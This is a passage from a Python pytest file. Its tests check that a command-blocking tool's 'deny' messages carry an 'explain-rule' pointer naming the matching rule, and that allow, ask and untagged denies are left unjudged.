        assert missing_rule_pointer("deny", text) is None

    def test_a_rule_deny_without_its_pointer_fails_naming_the_rule(self) -> None:
        failure = missing_rule_pointer("deny", "BLOCKED [R-PIPE-X]: pipe, and nothing else")
        assert failure is not None
        assert "R-PIPE-X" in failure
        assert "explain-rule" in failure

    def test_a_pointer_to_another_rule_does_not_count(self) -> None:
        text = "BLOCKED [R-PIPE-X]: pipe\nhd explain-rule R-OTHER"
        assert missing_rule_pointer("deny", text) is not None

    @pytest.mark.parametrize("decision", ["allow", "", "ask"])
    def test_only_a_deny_is_judged(self, decision: str) -> None:
        assert missing_rule_pointer(decision, "BLOCKED [R-PIPE-X]: pipe") is None

    def test_a_deny_filed_under_no_rule_is_not_judged(self) -> None:
        assert missing_rule_pointer("deny", "BLOCKED: a hand-written reason") is None
